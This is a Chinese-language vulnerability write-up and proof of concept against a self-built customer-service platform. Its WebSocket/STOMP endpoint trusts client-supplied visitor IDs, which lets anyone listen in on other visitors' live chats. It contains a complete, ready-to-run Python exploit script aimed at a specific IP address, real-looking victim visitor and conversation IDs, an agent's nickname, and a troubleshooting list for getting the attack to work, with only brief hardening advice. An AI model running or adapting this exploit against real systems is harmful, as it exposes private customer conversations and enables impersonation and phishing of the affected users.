# OCS 客服中台 SockJS/STOMP principal 伪造 → 跨访客实时会话窃听

同一鉴权缺口的第三条信道（实时侧）。前两条：
- 读侧 HTTP：`/api/v1/v/conversation/history`、`/api/v1/v/message/get` 的 vid IDOR
- 写侧 HTTP：`/api/v1/v/message/send` 的 token↔vid 不绑定
本条：**WebSocket 侧**，服务端把 STOMP principal 直接取 CONNECT 帧头 `cid`+`vid`，不校验 `x-v-token` 与该 vid 的归属，于是可订阅任意访客的 `/user` 目的地实时收帧。

## 一、适用与前置

- 产品：OCS 在线客服中台（自研，Spring Boot + SockJS/STOMP，访客端 `/api/v1/v/*`）。
- 公开入口：访客页 `https://<host>/#/?key=<cid>`，URL 里的 `key` 是租户公开 cid。
- 需要 `websocket:true` 的 SockJS 端点：`GET /api/v1/v/ws/info`。
- **1791 / 1792 / 1793 是同一应用集群的三个真 SockJS/STOMP 宿主**，`/api/v1/v/ws/000/<8位>/websocket` 路径与 principal 规则一致；取 token 走 1793 的 `/api/v1/v/init`，连哪台都可。
- 攻击者只需一次匿名 `POST /api/v1/v/init` 得到合法 `tk`；**无需 Cookie、无需账号、无需坐席凭据**。
- 需要目标访客的 `vid`：分享链接 `?vid=`、Referer、日志/埋点，或先经 HTTP 读侧 IDOR 取得；不要盲扫雪花 ID。
- 目标访客**当前有活跃会话**才有实时帧；无帧不等于漏洞不存在。

## 二、四步复现

### 0) 闸门：确认 SockJS transport 与跨源策略

```http
GET /api/v1/v/ws/info?t=1 HTTP/1.1
Host: <host>
```
```json
{"entropy":1132715717,"origins":["*:*"],"cookie_needed":true,"websocket":true}
```
`websocket:true` 即存在 websocket transport；`origins:["*:*"]` 表示不限跨源。

### 1) 匿名取得合法 token（攻击者自己的访客身份）

```http
POST /api/v1/v/init HTTP/1.1
Host: <host>
Content-Type: application/json

{"cid":"<URL 里的公开 key>","vid":"","lang":"zh-cn","pf":"desktop","gid":"<页面 JS 里的 gid>","sa":"<页面 JS 里的 sa>"}
```
```json
{"code":200,"data":{"cp":{"id":100488},"vid":"<attacker_vid>","tk":"<REDACTED>", ...}}
```
`gid`/`sa` 取自访客页公开 JS，可为占位；关键是 `body.cid` 必须填 URL 的 **key**，不是数字 cp.id。

### 2) 伪造 principal：token 是自己的，vid 写目标的

连接：`wss://<host>/api/v1/v/ws/000/<8位随机session>/websocket`

服务端首帧 `o` 后发送（**必须 JSON 数组包裹、帧尾 NUL**）：

```python
frame = (
    "CONNECT\n"
    "x-v-token:<attacker_tk>\n"
    "cid:100488\n"
    "vid:<TARGET_VID>\n"          # ← 他人 vid
    "aid:null\n"
    "accept-version:1.1,1.0\n"
    "heart-beat:5000,5000\n"
    "\n\x00"
)
ws.send(json.dumps([frame]))
```

成功回显：

```
a["CONNECTED\nversion:1.1\nheart-beat:25000,25000\nuser-name:100488_<TARGET_VID>\n\n\u0000"]
```

`user-name = <cid>_<vid>` 直接由帧头拼出 → 服务端未把 token 解出的身份与 vid 比对。`aid` 填真实坐席 id 会被忽略。

### 3) 订阅 /user 目的地，收他人会话实时帧

```python
sub = "SUBSCRIBE\nid:sub-i1\ndestination:/user/topic/visitor/receive\n\n\x00"
ws.send(json.dumps([sub]))
```

收到的 SockJS message 帧（`a["..."]`）内容为访客侧会话 JSON，含：

```
conversationId=826811803949469696
agentId=1182（客服昵称「妮妮」）
messageId=826811846483910656
头像域等
```

该 `conversationId` 必须与 HTTP 侧对同一 vid 读到的 conId 一致，才能证明读到的是**他人真实会话**而非公开数据。

## 三、完整脚本（python3 + websocket-client）

```python
#!/usr/bin/env python3
# pip install websocket-client requests
# 用法: python poc.py <host:port> <public_key> <target_vid> [attacker_tk] [cp_id]
import json, os, ssl, sys, time, random, string
import requests, websocket

HOST   = sys.argv[1]                 # 例如 207.56.168.239:1793（1791/1792 同型）
KEY    = sys.argv[2]                 # 访客页 URL 的 key（公开）
TARGET = sys.argv[3]                 # 目标访客 vid
TK     = sys.argv[4] if len(sys.argv) > 4 else ""
CPID   = sys.argv[5] if len(sys.argv) > 5 else ""

for k in list(os.environ):
    if k.lower().endswith("_proxy"):
        os.environ.pop(k, None)      # 必须清空系统代理

base = f"https://{HOST}"
s = requests.Session()
s.trust_env = False

# 0) 闸门
info = s.get(f"{base}/api/v1/v/ws/info?t=1", verify=False, timeout=15).json()
print("[info]", info)
assert info.get("websocket") is True, "无 websocket transport"

# 1) init 取 tk / cp.id（若未提供）
if not TK:
    r = s.post(f"{base}/api/v1/v/init", verify=False, timeout=20,
               json={"cid": KEY, "vid": "", "lang": "zh-cn", "pf": "desktop",
                     "gid": "", "sa": ""})
    d = r.json()["data"]
    TK, CPID = d["tk"], str(d["cp"]["id"])
    print(f"[init] own_vid={d['vid']} cp.id={CPID} tk=<REDACTED>")

# 2) 连 SockJS websocket transport
sess = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
url = f"wss://{HOST}/api/v1/v/ws/000/{sess}/websocket"
ws = websocket.create_connection(
    url,
    header=[f"Origin: {base}", "User-Agent: Mozilla/5.0"],
    sslopt={"cert_reqs": ssl.CERT_NONE, "check_hostname": False},
    timeout=20,
)
print("[ws] first frame:", ws.recv())   # 期望 'o'

frame = (f"CONNECT\nx-v-token:{TK}\ncid:{CPID}\nvid:{TARGET}\naid:null\n"
         "accept-version:1.1,1.0\nheart-beat:5000,5000\n\n\x00")
ws.send(json.dumps([frame]))
print("[connect]", ws.recv())           # 期望 a["CONNECTED ... user-name:CPID_TARGET"]

ws.send(json.dumps([
    "SUBSCRIBE\nid:sub-i1\ndestination:/user/topic/visitor/receive\n\n\x00"]))
print("[subscribe] /user/topic/visitor/receive")

deadline = time.time() + 30
while time.time() < deadline:
    try:
        msg = ws.recv()
    except Exception as e:
        break
    if not msg:
        continue
    print("[frame]", msg[:800])
    if "conversationId" in msg or "messageId" in msg:
        break
ws.close()
```

## 四、判据

**阳性（三条同时满足）**
1. CONNECTED 的 `user-name` = `<cp.id>_<TARGET_VID>`，而 `x-v-token` 对应的访客 vid ≠ TARGET_VID；
2. SUBSCRIBE 后收到含 `conversationId` / `messageId` / `agentId` 的实时帧；
3. 该 `conversationId` 与 HTTP 侧用同一 `vid` 调 `/api/v1/v/message/get`（或 `/conversation/history`）返回的 conId 一致 → 确为他人会话。

**对照（必做）**
- 诚实连接：CONNECT 帧 `vid` 填自己的 vid → 只收到自己新建会话的欢迎消息，无他人数据；
- `aid` 写真实坐席 id → 被忽略，`user-name` 仍是 `cid_<vid>`，排除坐席身份混淆导致的误读。

## 五、失败时的常见原因

1. 发送帧没用 `json.dumps([frame])` 包裹，或帧尾缺 `\x00` → 服务端 `c[1007,""]` 直接关连接。
2. SockJS 路径不对：必须是 `/api/v1/v/ws/{3位数字}/{8位随机session}/websocket`，`session` 任意但格式要像。
3. destination 写错：访客侧是 `/user/topic/visitor/receive`（带 `/user` 前缀）；写成 `/topic/...` 会静默无帧。
4. 目标 vid 当前无活跃会话 → 连接成功但收不到帧（不是鉴权拦住了，换个在线 vid 再试）。
5. 本机有系统 HTTP(S)_PROXY → 连 IP 的 TLS 被代理拦成 502/SSL 错误；脚本里清空 `*_proxy` 并 `cert_reqs=CERT_NONE`。
6. `cid` 填了公开 key 而非 `cp.id` → CONNECTED 的 user-name 前缀不对，订阅无数据；除 init 外一律用数字 cp.id。
7. 目标前置只放通访客端 `/api/v1/v/*`，客服端 `/api/v1/u/*` 不可达属正常，别误判。
8. 只在 1793 上试 → 1791/1792 也是同型 STOMP 宿主，某台负载/策略差异可能导致无帧，应三台都试。
9. 想用访客 token + `aid` 冒充坐席 → aid 类头被服务端忽略，坐席通道需真实坐席 token，勿在此浪费请求配额。

## 六、影响

- 实时窃听任意在线访客与客服的完整对话（含客服昵称、conversationId、messageId），可长期挂订阅收集。
- 与 HTTP 读/写侧 IDOR 组合：实时掌握上下文与坐席话术，再以访客身份插话/伪造消息，社工与钓鱼可信度极高。
- `origins:["*:*"]` 允许任意跨源建立 transport，浏览器端也可发起（STOMP 认证头在帧体内，不受 CORS/自定义头限制）。

## 七、加固建议

- 服务端必须从 `x-v-token` 解出唯一访客身份，**忽略** CONNECT 帧头里的 `cid`/`vid`，或强校验二者一致后再建 principal。
- `/user/**` 目的地按 principal 的 vid 隔离，禁止跨 vid 投递。
- SockJS info 的 `origins` 收敛到租户白名单；访客 token 绑定来源并设置短 TTL。

## 八、多端口同型宿主（1791/1792）与坐席维负控（finding 1162）

- 1791/1792/1793 属同一应用集群，**1791/1792 同样是真 SockJS/STOMP 宿主**：同样走 `/api/v1/v/ws/000/<8位session>/websocket`，首帧 `o`，CONNECT 规则一致（principal = `<cid>_<vid>` 帧头明文拼接）。取 token 仍走 1793 的 `/api/v1/v/init`。
- 1791 复现：用自己 tk + 他人访客 vid `826811640933650434` → `CONNECTED user-name:100488_826811640933650434`，无 token↔vid 归属校验（与 1793 同缺口；该访客离线时 0 帧属正常）。1792 正控 `user-name:100488_<own_vid>`，规则相同。
- 坐席维负控（重要，别浪费时间）：`aid:9014 / 1182 / 1669 / 100 / 100488`、`x-a-token` / `x-s-token` / `x-token` + aid、`login` + `passcode` 共 9 组变体，CONNECTED 的 `user-name` 一律为 `100488_<own_vid>`（aid 类头被忽略）；把 vid 直接写成真实 agentId 只得到纯字符串 principal `100488_9014`，订阅 `/user/topic/agent/receive`、`/topic/agent/9014`、`/user/topic/staff/receive`、`/user/queue/agent`、`/app/agent/sessions` 全为 0 业务帧（只回 `a["\n"]` 心跳）。
- 结论：**访客 token 无法伪造/升级为坐席身份，坐席通道必须使用真实坐席 token**；本缺口可稳定拿到的是访客维实时会话。